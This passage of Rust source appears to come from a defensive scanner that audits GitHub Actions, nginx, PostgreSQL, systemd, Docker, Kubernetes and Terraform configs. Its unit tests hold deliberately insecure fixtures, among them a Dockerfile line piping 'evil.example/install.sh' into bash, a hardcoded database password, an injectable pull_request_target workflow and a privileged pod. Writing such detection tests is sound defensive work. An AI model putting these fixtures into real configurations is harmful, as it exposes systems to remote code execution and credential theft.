                "Interpolating attacker-controlled event fields directly in run: leads to CI/CD command injection.",
                "Bind the expression via step env: and double-quote the shell variable",
                "        env:\n          UNTRUSTED_INPUT: ${{ github.event.pull_request.title }}\n        run: printf '%s\\n' \"$UNTRUSTED_INPUT\"",
                redactor,
                false,
            ));
        }

        if pr_target_re.is_match(raw_line) {
            has_pr_target = true;
        }

        if has_pr_target && head_checkout_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-GHA-002",
                alerts.len() + 1,
                "GitHub Actions pull_request_target checks out untrusted PR head code",
                Severity::Critical,
                "CWE-829",
                Some("T1195.002"),
                rel_path,
                line_no,
                raw_line,
                "Checking out fork PR head inside pull_request_target runs untrusted code with base repository secrets and write token.",
                "Use pull_request trigger or avoid checking out PR head under pull_request_target",
                "        # Do not checkout PR head ref under pull_request_target",
                redactor,
                false,
            ));
        }

        if write_all_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-GHA-003",
                alerts.len() + 1,
                "GitHub Actions workflow sets overly broad permissions: write-all",
                Severity::High,
                "CWE-269",
                Some("T1098"),
                rel_path,
                line_no,
                raw_line,
                "Granting write-all to GITHUB_TOKEN allows any compromised step to push code, releases, and packages.",
                "Restrict permissions to read-only (e.g. contents: read)",
                "permissions:\n  contents: read",
                redactor,
                false,
            ));
        }

        if let Some(caps) = uses_re.captures(raw_line) {
            let action_ref = caps[1].trim();
            if action_ref.starts_with("./")
                || action_ref.starts_with("../")
                || action_ref.starts_with("docker://")
            {
                continue;
            }
            if !sha_pin_re.is_match(action_ref) {
                alerts.push(make_iac_alert(
                    "VAEGIS-IAC-GHA-001",
                    alerts.len() + 1,
                    "GitHub Actions uses: is not pinned to an immutable 40-char commit SHA",
                    Severity::High,
                    "CWE-829",
                    Some("T1195.002"),
                    rel_path,
                    line_no,
                    raw_line,
                    "Mutable version tags (@v4, @main) can be silently retargeted upstream to execute malicious code in CI.",
                    "Pin action to its full 40-character commit SHA",
                    "        uses: owner/action@<40-char-commit-sha> # pinned",
                    redactor,
                    false,
                ));
            }
        }
    }

    alerts
}

fn scan_nginx_conf(rel_path: &str, content: &str, redactor: &SecretRedactor) -> Vec<VerifiedAlert> {
    let weak_tls_re =
        Regex::new(r"(?i)\bssl_protocols\b[^;]*(?:\bSSLv2\b|\bSSLv3\b|\bTLSv1(?:\.1)?(?:\s|;))")
            .expect("valid nginx tls regex");
    let server_tokens_re =
        Regex::new(r"(?i)\bserver_tokens\s+on\s*;").expect("valid server_tokens regex");

    let mut alerts = Vec::new();
    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if weak_tls_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-SYS-001",
                alerts.len() + 1,
                "Nginx enables deprecated TLSv1/TLSv1.1 or SSLv2/SSLv3 protocols",
                Severity::High,
                "CWE-327",
                Some("T1040"),
                rel_path,
                line_no,
                raw_line,
                "Legacy SSL/TLS versions are vulnerable to downgrade and padding-oracle attacks and fail TT09/PCI compliance.",
                "Restrict ssl_protocols to TLSv1.2 and TLSv1.3",
                "    ssl_protocols TLSv1.2 TLSv1.3;",
                redactor,
                false,
            ));
        }
        if server_tokens_re.is_match(raw_line) {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-SYS-002",
                alerts.len() + 1,
                "Nginx exposes version fingerprint via server_tokens on",
                Severity::Low,
                "CWE-200",
                Some("T1592"),
                rel_path,
                line_no,
                raw_line,
                "Broadcasting exact Nginx version numbers assists attackers in fingerprinting known CVEs.",
                "Disable server version disclosure",
                "    server_tokens off;",
                redactor,
                false,
            ));
        }
    }
    alerts
}

fn scan_pg_hba_conf(rel_path: &str, content: &str, redactor: &SecretRedactor) -> Vec<VerifiedAlert> {
    let mut alerts = Vec::new();
    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let tokens: Vec<&str> = trimmed.split_whitespace().collect();
        if tokens.len() < 5 {
            continue;
        }
        let conn_type = tokens[0].to_ascii_lowercase();
        if !conn_type.starts_with("host") {
            continue;
        }
        let address = tokens[3];
        let auth_method = tokens.last().copied().unwrap_or("").to_ascii_lowercase();
        let wide_addr = address == "0.0.0.0/0" || address == "::/0" || address.eq_ignore_ascii_case("all");
        let weak_auth = auth_method == "trust" || auth_method == "md5";

        if wide_addr && weak_auth {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-SYS-003",
                alerts.len() + 1,
                &format!(
                    "PostgreSQL pg_hba.conf allows '{auth_method}' authentication from '{address}'"
                ),
                Severity::Critical,
                "CWE-287",
                Some("T1078"),
                rel_path,
                line_no,
                raw_line,
                "Using 'trust' (passwordless) or legacy 'md5' on 0.0.0.0/0 enables unauthorized remote database compromise.",
                "Require scram-sha-256 over TLS (hostssl) restricted to private CIDR",
                "hostssl all all 10.0.0.0/8 scram-sha-256",
                redactor,
                false,
            ));
        }
    }
    alerts
}

fn scan_systemd_service(
    rel_path: &str,
    content: &str,
    redactor: &SecretRedactor,
) -> Vec<VerifiedAlert> {
    let cap_re = Regex::new(
        r"(?i)^\s*(?:CapabilityBoundingSet|AmbientCapabilities)\s*=\s*(.+)$",
    )
    .expect("valid systemd cap regex");

    let mut alerts = Vec::new();
    let mut in_service = false;
    let mut service_header_line: Option<(usize, String)> = None;
    let mut root_user_line: Option<(usize, String)> = None;
    let mut has_no_new_privs = false;
    let mut has_protect_system = false;

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }

        if trimmed.starts_with('[') && trimmed.ends_with(']') {
            in_service = trimmed.eq_ignore_ascii_case("[Service]");
            if in_service && service_header_line.is_none() {
                service_header_line = Some((line_no, raw_line.to_string()));
            }
            continue;
        }

        if !in_service {
            continue;
        }

        if let Some((k, v)) = trimmed.split_once('=') {
            let key = k.trim();
            let val = v.trim();
            if key.eq_ignore_ascii_case("User")
                && (val.eq_ignore_ascii_case("root") || val == "0")
            {
                root_user_line = Some((line_no, raw_line.to_string()));
            } else if key.eq_ignore_ascii_case("NoNewPrivileges")
                && (val.eq_ignore_ascii_case("yes") || val.eq_ignore_ascii_case("true"))
            {
                has_no_new_privs = true;
            } else if key.eq_ignore_ascii_case("ProtectSystem")
                && (val.eq_ignore_ascii_case("strict") || val.eq_ignore_ascii_case("full"))
            {
                has_protect_system = true;
            }
        }

        if let Some(caps) = cap_re.captures(raw_line) {
            let val = caps[1].trim();
            // Skip negated capability bounding sets (`~CAP_SYS_ADMIN`)
            if !val.starts_with('~') {
                let grants_bad = val.split_whitespace().any(|tok| {
                    tok.eq_ignore_ascii_case("CAP_SYS_ADMIN") || tok.eq_ignore_ascii_case("ALL")
                });
                if grants_bad {
                    alerts.push(make_iac_alert(
                        "VAEGIS-IAC-SYS-005",
                        alerts.len() + 1,
                        "Systemd unit grants CAP_SYS_ADMIN or ALL capabilities",
                        Severity::High,
                        "CWE-250",
                        Some("T1548"),
                        rel_path,
                        line_no,
                        raw_line,
                        "Granting CAP_SYS_ADMIN or ALL capabilities provides near-root privileges to the service.",
                        "Restrict CapabilityBoundingSet to only required capabilities",
                        "CapabilityBoundingSet=",
                        redactor,
                        false,
                    ));
                }
            }
        }
    }

    if let Some((svc_line, svc_raw)) = service_header_line {
        if let Some((u_line, u_raw)) = root_user_line {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-SYS-004",
                alerts.len() + 1,
                "Systemd [Service] runs as root (User=root)",
                Severity::High,
                "CWE-250",
                Some("T1543.002"),
                rel_path,
                u_line,
                &u_raw,
                "Running systemd services as root expands impact of service compromise to full host control.",
                "Run under a dedicated unprivileged user with NoNewPrivileges=yes and ProtectSystem=strict",
                "User=vaegis\nNoNewPrivileges=yes\nProtectSystem=strict",
                redactor,
                false,
            ));
        } else if !has_no_new_privs || !has_protect_system {
            alerts.push(make_iac_alert(
                "VAEGIS-IAC-SYS-004",
                alerts.len() + 1,
                "Systemd [Service] missing sandbox hardening (NoNewPrivileges=yes / ProtectSystem=strict)",
                Severity::Medium,
                "CWE-250",
                Some("T1543.002"),
                rel_path,
                svc_line,
                &svc_raw,
                "Without NoNewPrivileges=yes and ProtectSystem=strict, a compromised daemon can escalate privileges or modify host binaries.",
                "Add systemd sandboxing directives under [Service]",
                "[Service]\nNoNewPrivileges=yes\nProtectSystem=strict",
                redactor,
                false,
            ));
        }
    }

    alerts
}

/// Audits a single IaC/infrastructure file's content if its filename/content matches a supported type.
pub fn audit_iac_file(rel_path: &str, content: &str) -> Vec<VerifiedAlert> {
    let Some(kind) = classify_iac_file(rel_path, content) else {
        return Vec::new();
    };
    let redactor = SecretRedactor::new();
    match kind {
        IacFileKind::Dockerfile => scan_dockerfile(rel_path, content, &redactor),
        IacFileKind::KubernetesYaml => scan_kubernetes_yaml(rel_path, content, &redactor),
        IacFileKind::TerraformHcl => scan_terraform_hcl(rel_path, content, &redactor),
        IacFileKind::GitHubActions => scan_github_actions(rel_path, content, &redactor),
        IacFileKind::NginxConf => scan_nginx_conf(rel_path, content, &redactor),
        IacFileKind::PgHbaConf => scan_pg_hba_conf(rel_path, content, &redactor),
        IacFileKind::SystemdService => scan_systemd_service(rel_path, content, &redactor),
    }
}

/// Performs a strictly read-only, air-gapped IaC & infrastructure config audit over `root`.
pub fn audit_iac_directory(root: &Path, skip_tests: bool) -> Result<IacAuditReport, IacAuditError> {
    let canonical_root = fs::canonicalize(root).map_err(|source| IacAuditError::Io {
        path: root.display().to_string(),
        source,
    })?;

    let mut walk_builder = WalkBuilder::new(&canonical_root);
    walk_builder
        .hidden(false)
        .follow_links(false)
        .git_ignore(true)
        .git_global(true)
        .git_exclude(true)
        .ignore(true)
        .require_git(false)
        .add_custom_ignore_filename(".vaegisignore");

    walk_builder.filter_entry(move |e| {
        if e.depth() > 0 && e.file_type().map(|ft| ft.is_dir()).unwrap_or(false) {
            if let Some(name) = e.file_name().to_str() {
                if should_skip_dir(name) || (skip_tests && is_test_dir(name)) {
                    return false;
                }
            }
        }
        true
    });

    let mut files_scanned = 0usize;
    let mut skipped_files = 0usize;
    let mut alerts = Vec::new();
    let mut blind_spots: Vec<BlindSpot> = Vec::new();

    for entry_res in walk_builder.build() {
        let entry = match entry_res {
            Ok(e) => e,
            Err(err) => {
                skipped_files += 1;
                blind_spots.push(BlindSpot {
                    path: canonical_root.display().to_string(),
                    stage: "iac".to_string(),
                    reason: format!("directory_walk_error: {err}"),
                });
                continue;
            }
        };
        let path = entry.path();
        // Fast filename pre-filter before recording blind spots or reading file contents
        let lower_name = path
            .file_name()
            .and_then(|n| n.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        let candidate = lower_name == "dockerfile"
            || lower_name.starts_with("dockerfile.")
            || lower_name.ends_with(".dockerfile")
            || lower_name.ends_with(".tf")
            || lower_name.ends_with(".tfvars")
            || lower_name.ends_with(".yml")
            || lower_name.ends_with(".yaml")
            || lower_name == "pg_hba.conf"
            || (lower_name.starts_with("nginx") && lower_name.ends_with(".conf"))
            || lower_name.ends_with(".nginx.conf")
            || lower_name.ends_with(".service");
        if !candidate {
            continue;
        }

        let rel_str = if canonical_root.is_file() {
            path.file_name()
                .map(|n| n.to_string_lossy().into_owned())
                .unwrap_or_else(|| path.to_string_lossy().replace('\\', "/"))
        } else {
            path.strip_prefix(&canonical_root)
                .unwrap_or(path)
                .to_string_lossy()
                .replace('\\', "/")
        };

        let meta = match fs::symlink_metadata(path) {
            Ok(m) => m,
            Err(err) => {
                skipped_files += 1;
                blind_spots.push(BlindSpot {
                    path: rel_str,
                    stage: "iac".to_string(),
                    reason: format!("metadata_unreadable: {err}"),
                });
                continue;
            }
        };
        if meta.file_type().is_symlink() {
            skipped_files += 1;
            blind_spots.push(BlindSpot {
                path: rel_str,
                stage: "iac".to_string(),
                reason: "symlink_rejected".to_string(),
            });
            continue;
        }
        if !meta.is_file() {
            continue;
        }
        if meta.len() > MAX_IAC_FILE_BYTES {
            skipped_files += 1;
            blind_spots.push(BlindSpot {
                path: rel_str,
                stage: "iac".to_string(),
                reason: format!("file_too_large ({} bytes > 4 MiB)", meta.len()),
            });
            continue;
        }

        let content = match fs::read_to_string(path) {
            Ok(c) => c,
            Err(err) => {
                skipped_files += 1;
                blind_spots.push(BlindSpot {
                    path: rel_str,
                    stage: "iac".to_string(),
                    reason: format!("unreadable_or_non_utf8: {err}"),
                });
                continue;
            }
        };

        if classify_iac_file(&rel_str, &content).is_none() {
            continue;
        }

        files_scanned += 1;
        alerts.extend(audit_iac_file(&rel_str, &content));
    }

    alerts.sort_by(|a, b| {
        b.severity
            .cmp(&a.severity)
            .then_with(|| a.evidence.file_path.cmp(&b.evidence.file_path))
            .then_with(|| a.evidence.line_start.cmp(&b.evidence.line_start))
            .then_with(|| a.id.cmp(&b.id))
    });

    Ok(IacAuditReport {
        target_path: canonical_root.display().to_string(),
        files_scanned,
        skipped_files,
        alerts,
        rules_evaluated: IAC_RULE_COUNT,
        air_gapped: true,
        read_only: true,
        scanned_at: Timestamp::now().to_string(),
        blind_spots,
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;
    use tempfile::tempdir;

    fn rule_prefixes(alerts: &[VerifiedAlert]) -> HashSet<String> {
        alerts
            .iter()
            .map(|a| crate::baseline::canonical_rule_id(&a.id))
            .collect()
    }

    #[test]
    fn dockerfile_positive_and_negative_rules() {
        let bad_dockerfile = r#"FROM ubuntu:latest
RUN curl -fsSL https://evil.example/install.sh | bash
ADD http://insecure.example/app.tar.gz /app/
EXPOSE 22 5432
ENV DB_PASSWORD=super_secret_prod_pwd_99
RUN chmod 777 /app
USER root
"#;
        let alerts = audit_iac_file("Dockerfile", bad_dockerfile);
        let rules = rule_prefixes(&alerts);
        for expected in [
            "VAEGIS-IAC-DOCKER-001",
            "VAEGIS-IAC-DOCKER-002",
            "VAEGIS-IAC-DOCKER-003",
            "VAEGIS-IAC-DOCKER-004",
            "VAEGIS-IAC-DOCKER-005",
            "VAEGIS-IAC-DOCKER-006",
            "VAEGIS-IAC-DOCKER-007",
        ] {
            assert!(rules.contains(expected), "missing rule {expected}");
        }
        assert!(alerts
            .iter()
            .all(|a| a.source_kind == AlertSourceKind::IacConfig));

        let good_dockerfile = r#"FROM rust:1.86-slim@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef AS builder
WORKDIR /src
COPY . .

FROM gcr.io/distroless/cc-debian12@sha256:abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789
COPY --from=builder /src/app /app
EXPOSE 8080
USER 10001:10001
ENTRYPOINT ["/app"]
"#;
        let clean = audit_iac_file("Dockerfile.prod", good_dockerfile);
        assert!(clean.is_empty(), "unexpected alerts: {clean:?}");
    }

    #[test]
    fn kubernetes_positive_and_negative_rules() {
        let bad_k8s = r#"apiVersion: v1
kind: Pod
metadata:
  name: risky
spec:
  hostNetwork: true
  hostPID: true
  volumes:
    - name: sock
      hostPath:
        path: /var/run/docker.sock
    - name: etc
      hostPath:
        path: /etc
  containers:
    - name: app
      image: nginx:1.27
      securityContext:
        privileged: true
        runAsUser: 0
        allowPrivilegeEscalation: true
        readOnlyRootFilesystem: false
        capabilities:
          add:
            - SYS_ADMIN
"#;
        let alerts = audit_iac_file("deploy/pod.yaml", bad_k8s);
        let rules = rule_prefixes(&alerts);
        for expected in [
            "VAEGIS-IAC-K8S-001",
            "VAEGIS-IAC-K8S-002",
            "VAEGIS-IAC-K8S-003",
            "VAEGIS-IAC-K8S-004",
            "VAEGIS-IAC-K8S-005",
            "VAEGIS-IAC-K8S-006",
            "VAEGIS-IAC-K8S-007",
            "VAEGIS-IAC-K8S-008",
            "VAEGIS-IAC-K8S-009",
        ] {
            assert!(rules.contains(expected), "missing rule {expected}");
        }

        // Non-K8s YAML (no apiVersion + kind) must not trigger K8s rules
        let non_k8s = "privileged: true\nhostNetwork: true\n";
        assert!(audit_iac_file("config.yaml", non_k8s).is_empty());

        let safe_k8s = r#"apiVersion: v1
kind: Pod
metadata:
  name: hardened
spec:
  hostNetwork: false
  hostPID: false
  containers:
    - name: app
      image: app:1.2.3
      securityContext:
        privileged: false
        runAsNonRoot: true
        runAsUser: 10001
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
"#;
        assert!(audit_iac_file("deploy/safe.yaml", safe_k8s).is_empty());
    }

    #[test]
    fn terraform_positive_and_negative_rules() {
        let bad_tf = r#"resource "aws_security_group" "ssh" {
  ingress {
    from_port   = 22
    to_port     = 22
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}

resource "aws_s3_bucket" "public" {
  acl = "public-read"
}

resource "aws_s3_bucket_public_access_block" "b" {
  block_public_acls = false
}

resource "aws_db_instance" "db" {
  publicly_accessible = true
  storage_encrypted   = false
}

data "aws_iam_policy_document" "admin" {
  statement {
    actions   = ["*"]
    resources = ["*"]
  }
}

resource "aws_instance" "vm" {
  metadata_options {
    http_tokens = "optional"
  }
}
"#;
        let alerts = audit_iac_file("infra/main.tf", bad_tf);
        let rules = rule_prefixes(&alerts);
        for expected in [
            "VAEGIS-IAC-TF-001",
            "VAEGIS-IAC-TF-002",
            "VAEGIS-IAC-TF-003",
            "VAEGIS-IAC-TF-004",
            "VAEGIS-IAC-TF-005",
            "VAEGIS-IAC-TF-006",
            "VAEGIS-IAC-TF-007",
        ] {
            assert!(rules.contains(expected), "missing rule {expected}");
        }

        let clean_tf = r#"resource "aws_security_group" "web" {
  ingress {
    from_port   = 443
    to_port     = 443
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"]
  }
}
resource "aws_db_instance" "db" {
  publicly_accessible = false
  storage_encrypted   = true
}
resource "aws_instance" "vm" {
  metadata_options {
    http_tokens = "required"
  }
}
"#;
        assert!(audit_iac_file("infra/clean.tf", clean_tf).is_empty());
    }

    #[test]
    fn github_actions_and_system_configs_positive_and_negative() {
        let bad_gha = r#"name: PR
on:
  pull_request_target:
permissions: write-all
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: ./local-action
      - run: |
          echo "PR: ${{ github.event.pull_request.title }}"
"#;
        let gha_alerts = audit_iac_file(".github/workflows/pr.yml", bad_gha);
        let gha_rules = rule_prefixes(&gha_alerts);
        for expected in [
            "VAEGIS-IAC-GHA-001",
            "VAEGIS-IAC-GHA-002",
            "VAEGIS-IAC-GHA-003",
            "VAEGIS-IAC-GHA-004",
        ] {
            assert!(gha_rules.contains(expected), "missing rule {expected}");
        }

        let bad_nginx = "ssl_protocols TLSv1 TLSv1.1 TLSv1.2;\nserver_tokens on;\n";
        let ng_rules = rule_prefixes(&audit_iac_file("nginx.conf", bad_nginx));
        assert!(ng_rules.contains("VAEGIS-IAC-SYS-001"));
        assert!(ng_rules.contains("VAEGIS-IAC-SYS-002"));

        let good_nginx = "ssl_protocols TLSv1.2 TLSv1.3;\nserver_tokens off;\n";
        assert!(audit_iac_file("nginx.conf", good_nginx).is_empty());

        let bad_pg = "host all all 0.0.0.0/0 trust\n";
        assert!(rule_prefixes(&audit_iac_file("pg_hba.conf", bad_pg))
            .contains("VAEGIS-IAC-SYS-003"));
        let good_pg = "hostssl all all 10.0.0.0/8 scram-sha-256\n";
        assert!(audit_iac_file("pg_hba.conf", good_pg).is_empty());

        let bad_svc = "[Service]\nUser=root\nCapabilityBoundingSet=CAP_SYS_ADMIN\n";
        let svc_rules = rule_prefixes(&audit_iac_file("app.service", bad_svc));
        assert!(svc_rules.contains("VAEGIS-IAC-SYS-004"));
        assert!(svc_rules.contains("VAEGIS-IAC-SYS-005"));

        let good_svc = "[Service]\nUser=vaegis\nNoNewPrivileges=yes\nProtectSystem=strict\nCapabilityBoundingSet=~CAP_SYS_ADMIN\n";
        assert!(audit_iac_file("app.service", good_svc).is_empty());
    }

    #[test]
    fn directory_audit_respects_skip_tests_and_dogfoods_zero_fp_on_vaegis_public() {
        let dir = tempdir().unwrap();
        let test_dir = dir.path().join("tests");
        fs::create_dir_all(&test_dir).unwrap();
        fs::write(test_dir.join("Dockerfile"), "FROM ubuntu:latest\n").unwrap();

        let skipped = audit_iac_directory(dir.path(), true).unwrap();
        assert!(skipped.alerts.is_empty());
        let included = audit_iac_directory(dir.path(), false).unwrap();
        assert!(!included.alerts.is_empty());

        // Dogfood on vaegis-public itself -> MUST be 0 false positives!
        let workspace_root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .parent()
            .unwrap()
            .parent()
            .unwrap()
            .to_path_buf();
        let report = audit_iac_directory(&workspace_root, true).unwrap();
        assert!(report.files_scanned >= 1);
        assert!(report.air_gapped);
        assert!(report.read_only);
        assert!(
            report.alerts.is_empty(),
            "unexpected IaC false positives on vaegis-public: {:?}",
            report.alerts
        );
    }
}
